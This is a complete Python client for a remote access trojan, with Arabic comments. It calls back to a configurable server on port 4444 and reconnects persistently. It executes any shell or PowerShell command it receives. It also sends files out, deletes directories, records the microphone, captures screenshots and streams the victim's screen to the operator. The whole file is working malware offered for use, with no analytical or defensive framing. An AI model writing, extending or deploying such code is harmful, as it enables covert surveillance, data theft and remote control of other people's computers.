
#####################
#### target Side ####
#####################
# pip install sounddevice scipy pyautogui vidstream

import socket as so
import subprocess as sub
import os
import shutil as sh
import sounddevice as sd
from scipy.io.wavfile import write
from datetime import datetime
import time
import pyautogui as sc
from vidstream import ScreenShareClient
import threading as th

# =========================================================
# ================ إعدادات إعادة الاتصال ==================
# =========================================================
ip = "127.0.0.1"       # ضع IP السيرفر هنا
port = 4444

RECONNECT_DELAY_INIT = 3
RECONNECT_DELAY_MAX  = 60
RECONNECT_FACTOR     = 2

stop_program = False


# =========================================================
# ================ دوال مساعدة ============================
# =========================================================
def connect_to_server():
    delay = RECONNECT_DELAY_INIT
    attempt = 0
    while not stop_program:
        attempt += 1
        try:
            s = so.socket(so.AF_INET, so.SOCK_STREAM)
            s.settimeout(10)
            s.connect((ip, port))
            s.settimeout(None)
            print(f"[+] Connection Done (attempt #{attempt})")
            return s
        except Exception as e:
            print(f"[!] Connection failed (attempt #{attempt}): {e}")
            print(f"[*] Retrying in {delay}s ...")
            try:
                time.sleep(delay)
            except KeyboardInterrupt:
                print("\n[!] Interrupted by user.")
                return None
            delay = min(delay * RECONNECT_FACTOR, RECONNECT_DELAY_MAX)
    return None


def send_msg(sock, text: str):
    """إرسال نص مع حجمه (8 بايت) — البروتوكول الموحد لكل الرسائل النصية"""
    data = text.encode('utf-8')
    sock.sendall(len(data).to_bytes(8, 'big'))
    sock.sendall(data)


def send_bytes(sock, data: bytes):
    """إرسال بيانات ثنائية مع حجمها (8 بايت)"""
    sock.sendall(len(data).to_bytes(8, 'big'))
    sock.sendall(data)


def handle_command(sock, command):
    # --- exit / stop ---
    if command in ('exit', 'stop'):
        try:
            sock.close()
        except:
            pass
        return False

    # --- clear ---
    elif command == 'clear':
        return True

    # --- cd ---
    elif command.startswith('cd '):
        com = command.split('cd ', 1)
        if os.path.exists(com[1]):
            os.chdir(com[1])
            send_msg(sock, f'Path Change: {com[1]}')
        else:
            send_msg(sock, 'No Such Path')
        return True

    # --- makedir ---
    elif command.startswith('makedir '):
        com = command.split("makedir ", 1)
        try:
            os.mkdir(com[1])
            send_msg(sock, f'Directory Created : {com[1]}')
        except:
            send_msg(sock, f'No Directory Created: {com[1]}')
        return True

    # --- rmdir ---
    elif command.startswith('rmdir '):
        com = command.split("rmdir ", 1)
        if os.path.exists(com[1]):
            sh.rmtree(com[1])
            send_msg(sock, f'Directory Removed: {com[1]}')
        else:
            send_msg(sock, f'Directory is not found : {com[1]}')
        return True

    # --- download ---
    elif command.startswith("download "):
        com = command.split("download ", 1)
        try:
            if os.path.exists(com[1]):
                if os.path.isfile(com[1]):
                    file_name = com[1]
                    file_size = os.path.getsize(com[1])
                    # نرسل الحجم كرسالة نصية موحدة
                    send_msg(sock, str(file_size))
                    with open(file_name, 'rb') as file:
                        while chunk := file.read(4096):
                            sock.sendall(chunk)
                else:
                    send_msg(sock, f'This is not File: {com[1]}')
            else:
                send_msg(sock, f'File is not Found: {com[1]}')
        except Exception as e:
            try:
                send_msg(sock, f"File is not Sent: {e}")
            except:
                pass
        return True

    # --- upload ---
    elif command.startswith('upload '):
        com = command.split('upload ', 1)
        try:
            file_name = os.path.basename(com[1])
            # السيرفر بيبعت الحجم كرسالة موحدة (8 بايت + نص)
            size_data = b''
            while len(size_data) < 8:
                chunk = sock.recv(8 - len(size_data))
                if not chunk:
                    raise ConnectionError("closed")
                size_data += chunk
            size_len = int.from_bytes(size_data, 'big')
            file_size = int(sock.recv(size_len).decode('utf-8'))
            chunk_size = 0
            with open(file_name, 'wb') as file:
                while chunk_size < file_size:
                    chunk = sock.recv(4096)
                    if not chunk:
                        break
                    file.write(chunk)
                    chunk_size += len(chunk)
        except Exception as e:
            try:
                send_msg(sock, f'File Not Received: {com[1]} | {e}')
            except:
                pass
        return True

    # --- record ---
    elif command.startswith("record "):
        file_name = None
        try:
            com = command.split('record ', 1)
            now = datetime.now()
            formatted = now.strftime('%d-%m-%Y %H-%M-%S')
            file_name = f'{formatted}.wav'
            send_msg(sock, file_name)   # اسم الملف كرسالة موحدة
            Seconds = int(com[1])
            fs = 48000
            Recording = sd.rec(int(Seconds * fs), samplerate=fs, channels=1, dtype='int16')
            sd.wait()
            write(file_name, fs, Recording)
            time.sleep(1)
            file_size = os.path.getsize(file_name)
            send_msg(sock, str(file_size))   # الحجم كرسالة موحدة
            with open(file_name, 'rb') as file:
                while chunk := file.read(4096):
                    sock.sendall(chunk)
            time.sleep(1)
            os.remove(file_name)
        except Exception as e:
            try:
                # نرسل رسالة خطأ موحدة بدل النص الحر
                send_msg(sock, f'Recording Stop: {e}')
            except:
                pass
            if file_name and os.path.exists(file_name):
                try:
                    os.remove(file_name)
                except:
                    pass
        return True

    # --- screenshot ---
    elif command.startswith('screenshot'):
        file_name = None
        try:
            now = datetime.now()
            formatted = now.strftime('%d-%m-%Y %H-%M-%S')
            screen = sc.screenshot()
            file_name = f'{formatted}.png'
            screen.save(file_name)
            file_size = os.path.getsize(file_name)
            send_msg(sock, file_name)
            time.sleep(0.5)
            send_msg(sock, str(file_size))
            with open(file_name, 'rb') as file:
                while chunk := file.read(4096):
                    sock.sendall(chunk)
            os.remove(file_name)
        except Exception as e:
            try:
                send_msg(sock, f'Screenshot Error: {e}')
            except:
                pass
            if file_name and os.path.exists(file_name):
                try:
                    os.remove(file_name)
                except:
                    pass
        return True

    # --- screenshare ---
    elif command == 'screenshare':
        def Share_Screen():
            Resolution = sock.recv(1024).decode('utf-8')
            if int(Resolution) == 1:
                x, y = 1920, 1080
            elif int(Resolution) == 2:
                x, y = 1600, 900
            elif int(Resolution) == 3:
                x, y = 1280, 720
            elif int(Resolution) == 4:
                x, y = 1024, 768
            elif int(Resolution) == 5:
                x, y = 800, 600

            else:
                x, y = 800, 600

            try:
                share_port = int(sock.recv(1024).decode('utf-8'))
            except:
                share_port = 4001

            Client_side = ScreenShareClient(ip, share_port, x_res=x, y_res=y)
            Client_thread = th.Thread(target=Client_side.start_stream)
            Client_thread.start()

            status = True
            while status:
                try:
                    action = sock.recv(1024).decode('utf-8')
                    if action.lower() == 'e':
                        Client_side.stop_stream()
                        status = False
                except:
                    status = False
        Share_Screen()
        return True

    # --- أي أمر آخر → shell ---
    else:
        try:
            if os.name == 'nt':
                Terminal = sub.run(
                    ['powershell.exe', command],
                    shell=True,
                    stdout=sub.PIPE,
                    stderr=sub.STDOUT
                )
            else:
                Terminal = sub.run(
                    command,
                    shell=True,
                    stdout=sub.PIPE,
                    stderr=sub.STDOUT,
                    cwd=os.getcwd(),
                    env=os.environ.copy()
                )
            Output = Terminal.stdout
            if not Output:
                Output = b"[+] Command executed (no output)\n"
            send_bytes(sock, Output)
        except Exception as e:
            try:
                send_bytes(sock, f"Error: {e}".encode('utf-8'))
            except:
                pass
        return True


# =========================================================
# ================== الحلقة الرئيسية ======================
# =========================================================
while not stop_program:
    sock = connect_to_server()
    if sock is None:
        break

    try:
        while True:
            try:
                command = sock.recv(4096).decode('utf-8')
            except (ConnectionResetError, ConnectionAbortedError, OSError) as e:
                print(f"[!] Connection lost: {e}")
                break

            if not command:
                print("[!] Server closed connection.")
                break

            try:
                keep = handle_command(sock, command)
            except (ConnectionResetError, ConnectionAbortedError, BrokenPipeError, OSError) as e:
                print(f"[!] Connection dropped during command: {e}")
                break
            except Exception as e:
                print(f"[!] Command error: {e}")
                try:
                    send_bytes(sock, f"Error: {e}".encode('utf-8'))
                except:
                    break
                keep = True

            if not keep:
                stop_program = True
                break

    finally:
        try:
            sock.close()
        except:
            pass

    if not stop_program:
        print("[*] Reconnecting ...")

print("[+] Client stopped.")